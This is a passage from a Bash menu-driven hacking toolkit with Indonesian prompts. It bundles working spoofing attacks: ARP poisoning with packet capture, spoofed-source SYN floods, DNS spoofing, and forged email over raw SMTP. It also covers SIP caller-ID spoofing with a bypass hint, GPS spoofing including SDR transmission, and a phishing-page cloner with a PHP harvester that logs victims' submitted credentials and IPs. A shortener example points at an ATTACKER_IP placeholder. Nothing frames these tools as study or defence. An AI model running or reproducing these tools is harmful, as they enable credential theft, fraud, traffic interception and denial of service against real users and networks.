    echo -e "${YELLOW}══════ ARP SPOOF ATTACK ══════${NC}"
    echo -e "  Victim: ${GREEN}$target${NC}"
    echo -e "  Gateway: ${GREEN}$gateway${NC}"
    echo -e "  Interface: ${GREEN}$iface${NC}"
    echo ""
    echo -e "${YELLOW}Pilih aksi:${NC}"
    echo "  1) Start ARP spoof (forward packets)"
    echo "  2) Start ARP spoof + capture"
    echo "  3) Stop ARP spoof (restore ARP)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r arp_choice
    case $arp_choice in
        1)
            echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
            arpspoof -i "$iface" -t "$target" "$gateway" &>/dev/null &
            arpspoof -i "$iface" -t "$gateway" "$target" &>/dev/null &
            success "ARP spoof aktif! IP forwarding enabled."
            echo -e "${YELLOW}Matikan: kill $(pgrep -f arpspoof)${NC}"
            echo -e "${YELLOW}Matikan forwarding: echo 0 > /proc/sys/net/ipv4/ip_forward${NC}"
            ;;
        2)
            echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
            arpspoof -i "$iface" -t "$target" "$gateway" &>/dev/null &
            arpspoof -i "$iface" -t "$gateway" "$target" &>/dev/null &
            info "Capturing packets..."
            timeout 30 tcpdump -i "$iface" -XX host "$target" 2>/dev/null
            kill $(pgrep -f arpspoof) 2>/dev/null
            echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
            ;;
        3)
            kill $(pgrep -f arpspoof) 2>/dev/null
            echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
            success "ARP spoof dihentikan."
            ;;
    esac
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 9: SPOOFING — Spoofing Attacks
# ══════════════════════════════════════════════════════════════
show_hacker_cat9() {
    while true; do
        banner
        header " CAT 9 — SPOOFING (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} MAC Spoof         — Change MAC address"
        echo -e "${RED}  2)${NC} IP Spoof          — IP address spoofing (crafted packets)"
        echo -e "${RED}  3)${NC} ARP Spoof         — ARP cache poisoning (detail)"
        echo -e "${RED}  4)${NC} DNS Spoof         — DNS response spoofing"
        echo -e "${RED}  5)${NC} Email Spoof       — Send spoofed email"
        echo -e "${RED}  6)${NC} Caller ID Spoof   — Spoof caller ID (telephony)"
        echo -e "${RED}  7)${NC} Web Spoof         — URL/phishing page spoof"
        echo -e "${RED}  8)${NC} GPS Spoof         — GPS location spoofing"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_spoof_mac ;;
            2) run_spoof_ip ;;
            3) run_spoof_arp ;;
            4) run_spoof_dns ;;
            5) run_spoof_email ;;
            6) run_spoof_caller ;;
            7) run_spoof_web ;;
            8) run_spoof_gps ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_spoof_mac() {
    banner
    header "MAC SPOOF — Change MAC Address"
    echo ""
    install_if_missing "macchanger"
    echo -ne "${GREEN}[→]${NC} Interface (contoh: wlan0): "
    read -r iface
    [[ -z "$iface" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) Random MAC"
    echo "  2) Custom MAC"
    echo "  3) Show current MAC"
    echo "  4) Restore original MAC"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r mac_choice
    case $mac_choice in
        1)
            ip link set "$iface" down 2>/dev/null
            macchanger -r "$iface" 2>/dev/null
            ip link set "$iface" up 2>/dev/null
            success "Random MAC assigned!"
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} MAC address (contoh: 00:11:22:33:44:55): "
            read -r custom_mac
            [[ -z "$custom_mac" ]] && { warning "Batal"; pause; return; }
            ip link set "$iface" down 2>/dev/null
            macchanger -m "$custom_mac" "$iface" 2>/dev/null
            ip link set "$iface" up 2>/dev/null
            success "MAC changed to $custom_mac"
            ;;
        3)
            macchanger -s "$iface" 2>/dev/null
            ;;
        4)
            ip link set "$iface" down 2>/dev/null
            macchanger -p "$iface" 2>/dev/null
            ip link set "$iface" up 2>/dev/null
            success "Original MAC restored!"
            ;;
    esac
    pause
}

run_spoof_ip() {
    banner
    header "IP SPOOF — IP Address Spoofing"
    echo ""
    echo -e "${YELLOW}IP spoofing dengan crafted packets (hping3)${NC}"
    echo ""
    install_if_missing "hping3"
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Spoofed source IP: "
    read -r spoof_ip
    [[ -z "$spoof_ip" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Port (default: 80): "
    read -r port
    [[ -z "$port" ]] && port="80"
    echo ""
    echo -e "${YELLOW}Pilih tipe:${NC}"
    echo "  1) SYN flood (spoofed)"
    echo "  2) Ping sweep (spoofed ICMP)"
    echo "  3) Custom packet (raw)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r ip_choice
    echo ""
    info "Mengirim packet dengan source IP $spoof_ip..."
    case $ip_choice in
        1) hping3 -S -a "$spoof_ip" -p "$port" --flood "$target" 2>/dev/null ;;
        2) hping3 -1 -a "$spoof_ip" "$target" 2>/dev/null ;;
        3)
            echo -ne "${GREEN}[→]${NC} Flags (S=SYN, A=ACK, P=PUSH, etc): "
            read -r flags
            [[ -z "$flags" ]] && flags="S"
            hping3 -"$flags" -a "$spoof_ip" -p "$port" "$target" 2>/dev/null
            ;;
    esac
    pause
}

run_spoof_arp() {
    banner
    header "ARP SPOOF — ARP Cache Poisoning (Detail)"
    echo ""
    install_if_missing "arpspoof"
    install_if_missing "dsniff"
    echo -ne "${GREEN}[→]${NC} Interface: "
    read -r iface
    [[ -z "$iface" ]] && iface="eth0"
    echo -ne "${GREEN}[→]${NC} Target IP (victim): "
    read -r target
    echo -ne "${GREEN}[→]${NC} Gateway IP (router): "
    read -r gateway
    [[ -z "$target" || -z "$gateway" ]] && { warning "Target dan gateway diperlukan!"; pause; return; }
    echo ""
    echo -e "${YELLOW}══════ ARP SPOOF ══════${NC}"
    echo -e "  [1] Enable IP forwarding:   ${GREEN}echo 1 > /proc/sys/net/ipv4/ip_forward${NC}"
    echo -e "  [2] Spoof target:           ${GREEN}arpspoof -i $iface -t $target $gateway${NC}"
    echo -e "  [3] Spoof gateway:          ${GREEN}arpspoof -i $iface -t $gateway $target${NC}"
    echo ""
    echo -e "${YELLOW}Traffic akan melewati mesin ini.${NC}"
    echo -e "${YELLOW}Gunakan wireshark/tcpdump untuk capture.${NC}"
    echo ""
    if confirm "Mulai ARP spoof?"; then
        echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
        arpspoof -i "$iface" -t "$target" "$gateway" &>/dev/null &
        arpspoof -i "$iface" -t "$gateway" "$target" &>/dev/null &
        success "ARP spoof running! Tekan Ctrl+C untuk stop."
        echo -e "${YELLOW}Capturing traffic...${NC}"
        timeout 20 tcpdump -i "$iface" -n host "$target" 2>/dev/null
        kill $(pgrep -f arpspoof) 2>/dev/null
        echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
        success "ARP spoof stopped."
    fi
    pause
}

run_spoof_dns() {
    banner
    header "DNS SPOOF — DNS Response Spoofing"
    echo ""
    install_if_missing "ettercap-graphical"
    echo -ne "${GREEN}[→]${NC} Spoof domain: "
    read -r domain
    [[ -z "$domain" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Redirect to IP: "
    read -r redirect_ip
    [[ -z "$redirect_ip" ]] && redirect_ip="127.0.0.1"
    echo ""
    echo -e "${YELLOW}══════ DNS SPOOF CONFIG ══════${NC}"
    local dns_file="/tmp/etter_dns_spoof.dns"
    echo "# BlackHelix Tools DNS SPOOF" > "$dns_file"
    echo "$domain A $redirect_ip" >> "$dns_file"
    echo "*.$domain A $redirect_ip" >> "$dns_file"
    echo "$domain PTR $redirect_ip" >> "$dns_file"
    echo ""
    cat "$dns_file"
    echo ""
    echo -e "${YELLOW}Gunakan ettercap dengan filter:${NC}"
    echo "  ettercap -T -M arp -i eth0 -P dns_spoof -d"
    echo ""
    echo -e "${YELLOW}Atau gunakan dnsmasq:${NC}"
    echo "  address=/$domain/$redirect_ip"
    echo ""
    cp "$dns_file" "$BH_DIR/config/dns_spoof.conf" 2>/dev/null
    success "DNS spoof config: $BH_DIR/config/dns_spoof.conf"
    pause
}

run_spoof_email() {
    banner
    header "EMAIL SPOOF — Send Spoofed Email"
    echo ""
    echo -ne "${GREEN}[→]${NC} SMTP Server: "
    read -r smtp_server
    [[ -z "$smtp_server" ]] && smtp_server="localhost"
    echo -ne "${GREEN}[→]${NC} SMTP Port (default: 25): "
    read -r smtp_port
    [[ -z "$smtp_port" ]] && smtp_port="25"
    echo -ne "${GREEN}[→]${NC} From (spoofed): "
    read -r from_email
    [[ -z "$from_email" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} From name: "
    read -r from_name
    echo -ne "${GREEN}[→]${NC} To: "
    read -r to_email
    [[ -z "$to_email" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Subject: "
    read -r subject
    [[ -z "$subject" ]] && subject="Important Message"
    echo -ne "${GREEN}[→]${NC} Message body: "
    read -r body
    [[ -z "$body" ]] && body="This is a spoofed email."
    echo ""
    echo -e "${YELLOW}Pilih metode:${NC}"
    echo "  1) Send via telnet (manual SMTP)"
    echo "  2) Send via python (swaks)"
    echo "  3) Show SMTP commands manual"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r email_choice
    case $email_choice in
        1)
            info "Connecting to SMTP server..."
            {
                echo "EHLO localhost"
                echo "MAIL FROM:<$from_email>"
                echo "RCPT TO:<$to_email>"
                echo "DATA"
                echo "From: $from_name <$from_email>"
                echo "To: <$to_email>"
                echo "Subject: $subject"
                echo ""
                echo "$body"
                echo "."
                echo "QUIT"
            } | timeout 10 nc -v "$smtp_server" "$smtp_port" 2>/dev/null
            ;;
        2)
            install_if_missing "swaks"
            if command -v swaks &>/dev/null; then
                swaks --to "$to_email" --from "$from_email" --header "Subject: $subject" --body "$body" --server "$smtp_server:$smtp_port" 2>/dev/null
            else
                warning "swaks tidak ada. Install: apt install swaks"
            fi
            ;;
        3)
            echo -e "${YELLOW}=== Manual SMTP ===${NC}"
            echo "  nc -v $smtp_server $smtp_port"
            echo "  EHLO localhost"
            echo "  MAIL FROM:<$from_email>"
            echo "  RCPT TO:<$to_email>"
            echo "  DATA"
            echo "  From: $from_name <$from_email>"
            echo "  To: <$to_email>"
            echo "  Subject: $subject"
            echo "  "
            echo "  $body"
            echo "  ."
            echo "  QUIT"
            ;;
    esac
    pause
}

run_spoof_caller() {
    banner
    header "CALLER ID SPOOF — Spoof Caller ID (Telephony)"
    echo ""
    echo -e "${YELLOW}Pilih teknik spoofing:${NC}"
    echo "  1) SIP INVITE spoof (sipsak)"
    echo "  2) SIPp test call with custom CID"
    echo "  3) Generate SIP XML scenario"
    echo "  4) Twilio CLI caller ID"
    echo ""
    echo -ne "${GREEN}[->]${NC} Pilih: "
    read -r sip_choice
    case $sip_choice in
        1)
            install_if_missing "sipsak"
            echo -ne "${GREEN}[->]${NC} SIP server (sip.provider.com): "
            read -r sip_server
            echo -ne "${GREEN}[->]${NC} From number (spoofed CID): "
            read -r from_num
            echo -ne "${GREEN}[->]${NC} To number (target): "
            read -r to_num
            [[ -z "$sip_server" || -z "$from_num" || -z "$to_num" ]] && { warning "Batal"; pause; return; }
            echo ""
            echo -e "${YELLOW}══════ SIP INVITE SPOOF ══════${NC}"
            echo -e "  Target:  sip:${to_num}@${sip_server}"
            echo -e "  Spoofed: sip:${from_num}@${sip_server}"
            echo ""
            echo -e "${YELLOW}[1] OPTIONS probe (test):${NC}"
            sipsak -s "sip:$to_num@$sip_server" -f "sip:$from_num@$sip_server" -v 2>/dev/null | head -30
            echo ""
            echo -e "${YELLOW}[2] INVITE spoof (call):${NC}"
            sipsak -C "sip:$to_num@$sip_server" -f "sip:$from_num@$sip_server" 2>/dev/null
            echo ""
            echo -e "${YELLOW}══════ BYPASS SIP ══════${NC}"
            echo "  Kalau ditolak, inject langsung ke SIP proxy:"
            echo "  sipsak -C 'sip:target@provider' -f 'sip:spoofed@provider' -H proxy_ip -v"
            ;;
        2)
            install_if_missing "sipp"
            echo -ne "${GREEN}[->]${NC} SIP server IP: "
            read -r sip_ip
            echo -ne "${GREEN}[->]${NC} From number: "
            read -r from_num
            echo -ne "${GREEN}[->]${NC} To number: "
            read -r to_num
            echo ""
            local scenario_file="/tmp/sipp_spoof_$RANDOM.xml"
            cat > "$scenario_file" << 'SIPPEOF'
<?xml version="1.0" encoding="ISO-8859-1" ?>
<!DOCTYPE scenario SYSTEM "sipp.dtd">
<scenario name="Spoofed INVITE">
  <send retrans="500">
    <![CDATA[
      INVITE sip:[field1]@[remote_ip]:[remote_port] SIP/2.0
      Via: SIP/2.0/[transport] [local_ip]:[local_port];branch=z9hG4bK-1394-1-0
      From: "Spoofed" <sip:[field0]@[local_ip]>;tag=1
      To: <sip:[field1]@[remote_ip]>
      Call-ID: [call_id]
      CSeq: 1 INVITE
      Contact: sip:[field0]@[local_ip]
      Content-Length: 0
    ]]>
  </send>
  <recv response="100" optional="true"></recv>
  <recv response="180" optional="true"></recv>
  <recv response="200" optional="true"></recv>
  <send>
    <![CDATA[ACK sip:[field1]@[remote_ip] SIP/2.0]]>
  </send>
  <pause milliseconds="3000"/>
  <send>
    <![CDATA[BYE sip:[field1]@[remote_ip] SIP/2.0]]>
  </send>
  <recv response="200" optional="true"></recv>
</scenario>
SIPPEOF
            local srv_port=$(echo "$sip_ip" | grep -o ':[0-9]*' | cut -d: -f2)
            [[ -z "$srv_port" ]] && srv_port=5060
            sipp "$sip_ip:$srv_port" -sf "$scenario_file" -inf /dev/stdin <<< "$from_num:$to_num" -m 1 -trace_msg
            success "SIPp scenario executed"
            rm -f "$scenario_file"
            ;;
        3)
            echo -e "${YELLOW}=== SIP XML Scenario ===${NC}"
            echo -ne "${GREEN}[->]${NC} From number: "
            read -r from_num
            echo -ne "${GREEN}[->]${NC} To number: "
            read -r to_num
            [[ -z "$from_num" || -z "$to_num" ]] && { warning "Batal"; pause; return; }
            local out_file="$BH_DIR/output/sip_spoof_$(date +%Y%m%d_%H%M%S).xml"
            mkdir -p "$BH_DIR/output"
            cat > "$out_file" << SIPXML
<?xml version="1.0" encoding="ISO-8859-1" ?>
<scenario name="Spoofed Caller ID">
  <send>
    <![CDATA[
      INVITE sip:$to_num@REMOTE_IP SIP/2.0
      Via: SIP/2.0/UDP LOCAL_IP:5060;branch=z9hG4bK-1
      From: "Spoofed" <sip:$from_num@LOCAL_IP>;tag=1
      To: <sip:$to_num@REMOTE_IP>
      Call-ID: spoof_$(date +%s)@LOCAL_IP
      CSeq: 20 INVITE
      Contact: <sip:$from_num@LOCAL_IP>
      Content-Type: application/sdp
      Content-Length: 0
    ]]>
  </send>
</scenario>
SIPXML
            success "Scenario saved: $out_file"
            echo -e "${YELLOW}Run with: sipp REMOTE_IP -sf $out_file -m 1${NC}"
            ;;
        4)
            if command -v twilio &>/dev/null; then
                echo -ne "${GREEN}[->]${NC} Your Twilio number: "
                read -r twilio_from
                echo -ne "${GREEN}[->]${NC} Target number: "
                read -r twilio_to
                echo -ne "${GREEN}[->]${NC} Spoofed Caller ID (verified Twilio number): "
                read -r twilio_cid
                echo ""
                info "Making call... (CID: $twilio_cid)"
                twilio api:core:calls:create --from "$twilio_from" --to "$twilio_to" --url "http://demo.twilio.com/docs/voice.xml" --caller-id "$twilio_cid" 2>/dev/null || echo "  Failed. Gunakan: twilio api:core:incoming-phone-numbers:list --properties phoneNumber"
            else
                warning "Twilio CLI gak terinstall"
                echo "  Install: npm install -g twilio-cli"
                echo "  Config: twilio login"
            fi
            ;;
        *) warning "Batal" ;;
    esac
    pause
}

run_spoof_web() {
    banner
    header "WEB SPOOF — URL/Phishing Page Spoof"
    echo ""
    echo -ne "${GREEN}[→]${NC} URL target to spoof (contoh: https://login.example.com): "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    local out_dir="$BH_DIR/output/webspoof_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"
    echo ""
    echo -e "${YELLOW}Pilih teknik:${NC}"
    echo "  1) Clone page with httrack"
    echo "  2) Download with curl + add phishing form"
    echo "  3) URL shortener spoof"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r websp_choice
    case $websp_choice in
        1)
            install_if_missing "httrack"
            httrack "$url" -O "$out_dir/clone" --quiet 2>/dev/null
            if [[ -d "$out_dir/clone" ]]; then
                mv "$out_dir/clone"/*/* "$out_dir/" 2>/dev/null
                rm -rf "$out_dir/clone"
                success "Page cloned: $out_dir"
            fi
            ;;
        2)
            info "Downloading page..."
            curl -s -L -o "$out_dir/index.html" --user-agent "Mozilla/5.0" "$url" 2>/dev/null
            cat > "$out_dir/harvest.php" << 'PHPEOF'
<?php
$logfile = 'creds.txt';
$data = "";
foreach ($_POST as $k => $v) { $data .= "$k: $v\n"; }
$data .= "IP: " . $_SERVER['REMOTE_ADDR'] . " | " . date('Y-m-d H:i:s') . "\n---\n";
file_put_contents($logfile, $data, FILE_APPEND);
header('Location: https://www.google.com');
exit;
PHPEOF
            sed -i 's|<form|<form action="harvest.php" method="POST"|g' "$out_dir/index.html" 2>/dev/null
            touch "$out_dir/creds.txt"
            success "Phishing page: $out_dir"
            echo -e "${YELLOW}Serve: cd $out_dir && php -S 0.0.0.0:8080${NC}"
            ;;
        3)
            echo -e "${YELLOW}Buat link pendek yang mengarah ke halaman palsu:${NC}"
            echo "  1) bit.ly — https://bitly.com"
            echo "  2) TinyURL — https://tinyurl.com"
            echo "  3) is.gd — https://is.gd"
            echo ""
            echo -e "${YELLOW}Buat halaman palsu dulu, kemudian shorten URL-nya.${NC}"
            echo -e "${YELLOW}Contoh: curl -s 'https://is.gd/create.php?format=simple&url=ATTACKER_IP:8080'${NC}"
            ;;
    esac
    pause
}

run_spoof_gps() {
    banner
    header "GPS SPOOF — GPS Location Spoofing"
    echo ""
    echo -e "${YELLOW}Pilih metode:${NC}"
    echo ""
    echo "  1) ADB Android — geo fix (Android 6-10)"
    echo "  2) ADB Android — mock provider (Android 11+)"
    echo "  3) ADB iOS — locationd spoof"
    echo "  4) Generate fake GPX file"
    echo "  5) GPS SDR signal generator"
    echo ""
    echo -ne "${GREEN}[->]${NC} Pilih: "
    read -r gps_choice
    case $gps_choice in
        1|2)
            install_if_missing "adb"
            echo -ne "${GREEN}[->]${NC} Latitude (contoh: -6.21462): "
            read -r lat
            echo -ne "${GREEN}[->]${NC} Longitude (contoh: 106.84513): "
            read -r lon
            [[ -z "$lat" || -z "$lon" ]] && { warning "Batal"; pause; return; }
            if ! command -v adb &>/dev/null; then
                sudo apt-get install -y adb &>/dev/null
            fi
            info "Connecting ADB..."
            adb start-server 2>/dev/null
            local devices=$(adb devices | grep -v "List" | grep "device$")
            if [[ -z "$devices" ]]; then
                danger "No ADB device found! Connect Android with USB debugging enabled."
                pause
                return
            fi
            echo -e "${GREEN}[+]${NC} Device connected: $(echo "$devices" | head -1)"
            echo ""
            if [[ "$gps_choice" == "1" ]]; then
                info "Setting GPS via geo fix..."
                adb shell "geo fix $lon $lat" 2>/dev/null && success "GPS -> $lat, $lon via geo fix"
                adb shell "geo fix $lon $lat 10" 2>/dev/null  # with altitude
            else
                info "Setting GPS via mock provider..."
                adb shell "appops set com.google.android.gms android:mock_location allow" 2>/dev/null
                adb shell "cmd location set-location-enabled true" 2>/dev/null
                adb shell "am broadcast -a android.intent.action.GPS_FIX --el location:latitude $lat --el location:longitude $lon" 2>/dev/null
                adb shell "dumpsys location | grep -A 5 'last location'" 2>/dev/null | head -10
                success "Mock location set to $lat, $lon"
            fi
            echo ""
            echo -e "${YELLOW}Verify:${NC}"
            echo "  adb shell dumpsys location | grep -A 5 'last location'"
            echo "  Buka Google Maps di device — lokasi sudah pindah"
            ;;
        3)
            install_if_missing "libimobiledevice-utils"
            echo -ne "${GREEN}[->]${NC} Latitude: "
            read -r lat
            echo -ne "${GREEN}[->]${NC} Longitude: "
            read -r lon
            [[ -z "$lat" || -z "$lon" ]] && { warning "Batal"; pause; return; }
            echo ""
            if command -v idevicesetlocation &>/dev/null; then
                idevicesetlocation "$lat" "$lon"
                success "iOS location spoofed to $lat, $lon"
            else
                warning "idevicesetlocation not found. Install: apt install libimobiledevice-utils"
                echo "  Then: idevicesetlocation $lat $lon"
            fi
            ;;
        4)
            echo -ne "${GREEN}[->]${NC} Output file name: "
            read -r gpx_name
            [[ -z "$gpx_name" ]] && gpx_name="fake_route"
            local out_file="$BH_DIR/output/${gpx_name}.gpx"
            mkdir -p "$BH_DIR/output"
            echo -ne "${GREEN}[->]${NC} Start latitude: "
            read -r start_lat
            echo -ne "${GREEN}[->]${NC} Start longitude: "
            read -r start_lon
            echo -ne "${GREEN}[->]${NC} End latitude: "
            read -r end_lat
            echo -ne "${GREEN}[->]${NC} End longitude: "
            read -r end_lon
            echo -ne "${GREEN}[->]${NC} Number of waypoints: "
            read -r num_wp
            [[ -z "$num_wp" ]] && num_wp=10
            cat > "$out_file" << GPXEOF
<?xml version="1.0" encoding="UTF-8"?>
<gpx version="1.1" creator="FSOCIETY">
  <trk>
    <name>Spoofed Route</name>
    <trkseg>
GPXEOF
            for i in $(seq 0 $num_wp); do
                local ratio=$(echo "scale=4; $i / $num_wp" | bc -l 2>/dev/null || echo "0.$i")
                local step_lat=$(echo "scale=6; $start_lat + ($end_lat - $start_lat) * $ratio" | bc -l 2>/dev/null || echo "$start_lat")
                local step_lon=$(echo "scale=6; $start_lon + ($end_lon - $start_lon) * $ratio" | bc -l 2>/dev/null || echo "$start_lon")
                local ts=$(date -d "+${i} minutes" '+%Y-%m-%dT%H:%M:%SZ' 2>/dev/null || echo "2025-01-01T12:00:00Z")
                echo "      <trkpt lat=\"$step_lat\" lon=\"$step_lon\"><time>$ts</time></trkpt>" >> "$out_file"
            done
            cat >> "$out_file" << 'GPXEOF2'
    </trkseg>
  </trk>
</gpx>
GPXEOF2
            success "GPX file created: $out_file"
            echo -e "${YELLOW}Upload GPX ke GPS spoofing app atau gunakan mock provider${NC}"
            ;;
        5)
            echo -e "${YELLOW}=== GPS SDR ===${NC}"
            install_if_missing "hackrf"
            local out_dir="$BH_DIR/output/gps_sdr_$(date +%Y%m%d)"
            mkdir -p "$out_dir"
            echo -ne "${GREEN}[->]${NC} Latitude: "
            read -r lat
            echo -ne "${GREEN}[->]${NC} Longitude: "
            read -r lon
            echo -ne "${GREEN}[->]${NC} Altitude (meters): "
            read -r alt
            [[ -z "$alt" ]] && alt=10
            [[ -z "$lat" || -z "$lon" ]] && { warning "Batal"; pause; return; }
            echo ""
            info "Downloading GPS ephemeris data..."
            if [[ ! -f "$out_dir/brdc"* ]]; then
                wget -q "ftp://cddis.nasa.gov/gnss/data/daily/$(date +%Y)/brdc/BRDC00IGS_R_$(date +%Y)%j0000_01D_MN.20n" -O "$out_dir/brdc_current.20n" 2>/dev/null || \
                wget -q "https://raw.githubusercontent.com/osqzss/gps-sdr-sim/master/gps-sdr-sim/brdc3540.14n" -O "$out_dir/brdc_fallback.14n" 2>/dev/null || \
                warning "Gagal download ephemeris. Manual: git clone https://github.com/osqzss/gps-sdr-sim.git"
            fi
            echo ""
            echo -e "${YELLOW}Tools needed:${NC}"
            echo "  1) gps-sdr-sim (build from source)"
            echo "  git clone https://github.com/osqzss/gps-sdr-sim.git"
            echo "  cd gps-sdr-sim && make"
            echo "  ./gps-sdr-sim -e $out_dir/brdc*.20n -l $lat,$lon,$alt -b 8 -d 300"
            echo ""
            echo "  2) Transmit with HackRF:"
            echo "  hackrf_transfer -t GPS.bin -f 1575420000 -s 2600000 -a 1 -x 20"
            echo ""
            echo "  3) Transmit with bladeRF:"
            echo "  bladeRF-cli -s gps_script.txt"
            echo ""
            info "Simulasi GPS sinyal membutuhkan SDR hardware (HackRF/bladeRF)"
            ;;
        *) warning "Batal" ;;
    esac
    pause
}
